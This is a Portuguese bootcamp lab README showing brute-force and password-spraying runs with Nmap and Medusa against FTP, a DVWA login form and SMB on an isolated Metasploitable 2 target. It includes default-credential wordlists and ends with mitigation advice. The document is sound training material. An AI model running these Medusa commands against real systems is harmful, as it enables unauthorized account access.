# Simulação de Ataques de Força Bruta com Kali Linux e Medusa

Projeto prático desenvolvido para o **Bootcamp Santander Cibersegurança (DIO)**. O objetivo é demonstrar, em ambiente controlado e isolado, como funcionam ataques de força bruta e *password spraying* contra os serviços **FTP**, **Web (DVWA)** e **SMB**, além de documentar medidas de prevenção e mitigação.

> ⚠️ **Aviso Legal:** Todos os testes aqui descritos foram realizados exclusivamente em um ambiente de laboratório local e isolado (VirtualBox). A execução dessas técnicas contra sistemas sem autorização expressa é ilegal.

---

## 🛠️ Ambiente de Laboratório

* **Hipervisor:** VirtualBox
* **Rede:** Rede Interna (*Host-Only Adapter*) para isolamento total da internet
* **Máquina Atacante:** Kali Linux (`192.168.56.101`)
* **Máquina Alvo:** Metasploitable 2 (`192.168.56.102`)
* **Ferramentas utilizadas:** Nmap, Medusa e navegador web

---

## 1. Reconhecimento Inicial

Antes de iniciar os testes de credenciais, foi realizada uma varredura com o **Nmap** para identificar as portas e serviços ativos no alvo:

```bash
nmap -sV -p 21,80,139,445 192.168.56.102

21/tcp: FTP (vsftpd 2.3.4)

80/tcp: HTTP (Apache / DVWA)

139/445/tcp: SMB (Samba)

2. Wordlists Utilizadas
Para os testes em laboratório, foram criadas duas listas simples na pasta wordlists/:

users.txt:

Plaintext
admin
user
msfadmin
postgres
passwords.txt:

Plaintext
123456
password
admin
msfadmin
toor
3. Cenários de Ataque Simulados
A. Força Bruta em FTP
Teste de combinações de usuários e senhas contra o serviço FTP (porta 21) usando o módulo ftp do Medusa:

Bash
medusa -h 192.168.56.102 -U wordlists/users.txt -P wordlists/passwords.txt -M ftp
Validação de acesso: Após identificar a credencial válida (msfadmin:msfadmin), a conexão foi confirmada via terminal:

Bash
ftp 192.168.56.102
B. Automação em Formulário Web (DVWA)
Para o formulário de login do DVWA (com nível de segurança configurado em Low), utilizou-se o módulo web-form do Medusa enviando requisições POST:

Bash
medusa -h 192.168.56.102 -u admin -P wordlists/passwords.txt -M web-form -m FORM:"/dvwa/login.php^POST^username=^USER^&password=^PASS^&Login=Login" -m DENY-SIGNAL:"Login failed"
O que o comando faz: Testa as senhas para o usuário admin e identifica que a tentativa falhou quando a resposta contém o texto "Login failed".

C. Password Spraying em SMB
Em vez de testar várias senhas em um único usuário (o que pode bloquear a conta), foi testada uma senha comum para vários usuários no serviço SMB (porta 445):

Bash
medusa -h 192.168.56.102 -U wordlists/users.txt -p msfadmin -M smbnt
4. Medidas de Mitigação e Prevenção
Para proteger sistemas reais contra esse tipo de ataque, recomendam-se as seguintes práticas:

Política de senhas fortes: Uso de senhas longas, complexas e únicas (evitar credenciais padrão como admin:admin).

Bloqueio de conta e Rate Limiting: Limitar o número de tentativas falhas de login em um curto intervalo de tempo (ex: usando Fail2ban em serviços como FTP/SSH).

Autenticação Multifator (MFA): Exigir um segundo fator de verificação, tornando a descoberta da senha insuficiente para invasão.

Desativação de serviços legados e não utilizados: Fechar portas desnecessárias no firewall e substituir protocolos inseguros (como FTP puro por SFTP).

Monitoramento e Logs: Registrar e alertar sobre picos anormais de falhas de autenticação.

📚 Referências
Documentação Oficial do Medusa

Manual Oficial do Nmap

DVWA - Damn Vulnerable Web Application


---

**Descrição para colar lá na DIO ao clicar em "Entregar Projeto":**
> Documentação prática sobre simulação de ataques de força bruta e password spraying com Kali Linux e Medusa (FTP, DVWA/Web e SMB), incluindo reconhecimento com Nmap, wordlists de teste e medidas de mitigação.

**Link do seu repositório:**
`[https://github.com/eternal-jhonata/io-brute-force-medusa](https://github.com/eternal-jhonata/io-brute-force-medusa)`[cite: 11]
